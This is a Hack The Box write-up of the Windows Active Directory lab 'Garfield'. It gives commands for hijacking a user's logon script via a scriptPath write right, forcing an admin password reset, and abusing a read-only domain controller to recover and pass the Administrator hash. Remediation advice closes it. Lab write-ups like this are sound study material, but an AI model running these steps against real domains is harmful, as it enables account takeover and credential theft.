---
id: "HTB-2026-GARFIELD"
title: "HTB Garfield Writeup: Logon Script Hijack (Hard Windows)"
seoTitle: "HTB Garfield Writeup: Logon Script Hijack"
seoDescription: "HTB Garfield (garfield.htb) writeup, Hard Windows AD: logon script hijack via a scriptPath ACE to l.wilson_adm, then the Administrator hash cached on RODC."
excerpt: "HTB Garfield (garfield.htb) writeup, Hard Windows AD: logon script hijack via a scriptPath ACE to l.wilson_adm, then the Administrator hash cached on RODC."
date: "2026-12-08"
updated: "2026-12-08"
retired: "2026-11-07"
tags: ["WRITEUP", "HACKTHEBOX", "WINDOWS", "HARD", "ACTIVE-DIRECTORY", "SCRIPTPATH", "RODC", "PASS-THE-HASH"]
category: "WRITEUP"
platform: "HACKTHEBOX"
target_os: "WINDOWS"
difficulty: "HARD"
icon: "Terminal"
author: "0x7CC"
published: true
---

## Route through the machine

Garfield is a Hard Active Directory box built around two misconfigurations: a group that can rewrite other users' logon scripts, and a Read-Only Domain Controller that caches the real Administrator's credential. The chain recorded in the lab notes is **`j.arbuckle` → abuse the IT Support `scriptPath` write right to hijack `l.wilson`'s logon script → have that script reset `l.wilson_adm`'s password → WinRM as `l.wilson_adm` (user flag)**. From there the notes establish the escalation surface but stop before executing the final step; the Domain Admin stage below is reconstructed in neutral terms from a public walkthrough of the same machine, credited in References.

`garfield.htb` is the domain, `DC01.garfield.htb` the public DC, and `RODC01` an internal-only read-only DC at `192.168.100.2`. `<LAB_IP>` is the per-session address; passwords, the Administrator hash and flags are redacted as `<PASSWORD>`, `<ADMIN_HASH>` and so on. The DC clock runs about eight hours ahead, so Kerberos operations need `faketime "+8 hours"`.

## Confirm the surface

```bash
nmap -sCV -p- <LAB_IP> -oA nmap_full
```

The scan shows the DC services (Kerberos 88, LDAP/S 389/636, SMB 445, WinRM 5985, ADWS 9389) plus RDP (3389) and, notably, `2179/tcp` (Hyper-V VMConnect). That last port hints that `RODC01` is a VM hosted on `DC01`. The box is an assumed-breach scenario: `j.arbuckle` with a known password.

## Map the delegation and the RODC

Enumerate users, groups and especially writable attributes:

```bash
netexec ldap <LAB_IP> -u j.arbuckle -p '<PASSWORD>' --users
bloodyAD -u j.arbuckle -p '<PASSWORD>' -d garfield.htb --host <LAB_IP> get writable --otype USER --right WRITE --detail
```

Three facts drive the whole box:

- **IT Support (j.arbuckle's group) holds `WriteProperty` on the `scriptPath` attribute of every User object.** The ACE is inherited domain-wide (`Object type: Script-Path`, `Inherited type: User`).
- **`l.wilson` has `ForceChangePassword` over `l.wilson_adm`**, a privileged Tier 1 admin in Remote Management Users.
- **`RODC01` caches the Administrator credential**: its `msDS-RevealedList` includes `Administrator`, `RODC01$` and the RODC's own KDC account `krbtgt_8245`.

## Why the scriptPath write is a foothold

A user's `scriptPath` attribute names a logon script that Windows runs **at interactive logon**, resolving a relative value against `\\<domain>\NETLOGON\` (which is the same folder as `SYSVOL\<domain>\scripts\`). If you can write another user's `scriptPath` and drop a file into NETLOGON, you choose the code that runs when that user next logs on, in *their* security context.

j.arbuckle can write SYSVOL, so upload a batch script that runs an encoded PowerShell command. The clever part is what the script does: because it will execute as `l.wilson`, and `l.wilson` can force-change `l.wilson_adm`'s password, the script simply resets that admin account — no reverse shell or interactive callback needed.

```bash
# Build a logon script that resets l.wilson_adm's password (runs as l.wilson)
smbclient //<LAB_IP>/SYSVOL -U 'garfield.htb/j.arbuckle%<PASSWORD>' \
  -c 'put /tmp/evil.bat garfield.htb/scripts/evil.bat'

bloodyAD -u j.arbuckle -p '<PASSWORD>' -d garfield.htb --host <LAB_IP> \
  set object l.wilson scriptPath -v 'evil.bat'
```

The `evil.bat` payload base64-encodes a single command, `Set-ADAccountPassword -Identity l.wilson_adm -NewPassword <NEW_PASSWORD> -Reset`. Note that `net user` would fail with *Access Denied*: only the RSAT `Set-ADAccountPassword -Reset` cmdlet issues the SAMR Force-Change-Password operation that honours `l.wilson`'s `ForceChangePassword` right. The HTB simulation logs `l.wilson` on within a minute, the script fires, and the admin password changes silently.

```bash
evil-winrm -i <LAB_IP> -u l.wilson_adm -p '<NEW_PASSWORD>'   # -> user.txt
```

## Escalation surface as `l.wilson_adm`

Re-run the writable-object query as the admin account:

```bash
bloodyAD -u l.wilson_adm -p '<NEW_PASSWORD>' -d garfield.htb --host <LAB_IP> \
  get writable --otype COMPUTER --right WRITE --detail
```

`l.wilson_adm` has **WRITE on `CN=RODC01,OU=Domain Controllers`** (specifically `WriteAccountRestrictions`, the right that configures resource-based constrained delegation), and as a Tier 1 member he can add himself to the **`RODC Administrators`** group. These two rights are the keys to the RODC.

## Why a Read-Only DC can hand over Domain Admin

> The remaining steps are reconstructed from a public walkthrough of Garfield (see References); the lab notes identify the vulnerability and list the candidate techniques but do not record the final execution.

A Read-Only Domain Controller is designed to run where physical security is weak, so by default it stores *no* account secrets. It only caches the credentials of accounts named on its **password-replication allow list** (`msDS-RevealOnDemandGroup`), and a **deny list** (`msDS-NeverRevealGroup`) overrides the allow list. On Garfield the Administrator is already in `RODC01`'s revealed list, but to retrieve that hash an attacker needs to (1) hold administrative rights on the RODC and (2) ensure the Administrator is actually allowed to be cached.

1. **Take control of RODC01.** `l.wilson_adm`'s WRITE lets you set `msDS-AllowedToActOnBehalfOfOtherIdentity` on the RODC (RBCD) to obtain an administrative Kerberos context, and membership in `RODC Administrators` grants local admin on the box. (After changing group membership, re-authenticate so the new group SID is in your token.)
2. **Fix the allow/deny lists.** As RODC Administrators you can edit the replication policy: add `Administrator` to the Allowed list and clear the groups (Account/Backup/Server Operators, etc.) that deny it.

```powershell
Add-ADGroupMember -Identity "RODC Administrators" -Members "l.wilson_adm"
Add-ADDomainControllerPasswordReplicationPolicy -Identity RODC01 -AllowedList "Administrator"
# remove the deny-list groups so the allow takes effect
```

3. **Cache and recover the credential.** Force `DC01` to replicate the Administrator secret to `RODC01`, then read it from the RODC's memory:

```powershell
repadmin /rodcpwdrepl RODC01 DC01.garfield.htb "CN=Administrator,CN=Users,DC=garfield,DC=htb"
.\mimikatz.exe   # privilege::debug ; token::elevate ; lsadump::sam / secrets
```

An equivalent route that avoids forcing replication is an **RODC Golden Ticket**: forge a TGT for Administrator with the `krbtgt_8245` key (which the RODC holds) and, because Administrator is on the allow list, use a Rubeus **key-list** request so the full DC returns the Administrator hash. Either way you end with `<ADMIN_HASH>`.

## Domain Administrator and the root flag

With the Administrator NT hash, authenticate to `DC01` directly — NTLM proves knowledge of the hash, not the password, so pass-the-hash (or a DCSync) is enough:

```bash
netexec smb <LAB_IP> -u administrator -H <ADMIN_HASH>
```

That yields Domain Admin and the root flag on `DC01`.

## Remediation and checks

- Treat `scriptPath` as a privileged attribute. A broad, inherited WriteProperty on it across all users (as granted to IT Support here) is a domain-wide code-execution and password-reset primitive; scope the delegation to specific OUs and attributes.
- Audit `ForceChangePassword` edges, especially from an ordinary user to a Tier 1 admin — that single edge turned a logon-script trigger into an admin takeover.
- Harden the RODC: keep high-value principals (above all Administrator) off the password-replication allow list, keep them on the deny list, and restrict who can modify the RODC computer object or join `RODC Administrators`.
- Restrict WRITE / `WriteAccountRestrictions` on domain-controller objects to Domain Admins only, so RBCD cannot be configured against a DC.

## References

- Lab notes: `rstride/htb` `box/windows/hard/garfield/writeup.md` (foothold to `l.wilson_adm`, user flag, and the RODC escalation surface)
- [0xdf — HTB: Garfield](https://0xdf.gitlab.io/2026/11/07/htb-garfield.html) (retirement date 07 Nov 2026; source for the RODC allow-list edit and Administrator-credential recovery that the notes leave unexecuted)
- [Microsoft — Read-Only Domain Controllers and Password Replication Policy](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/virtual-dc/active-directory-read-only-domain-controllers)
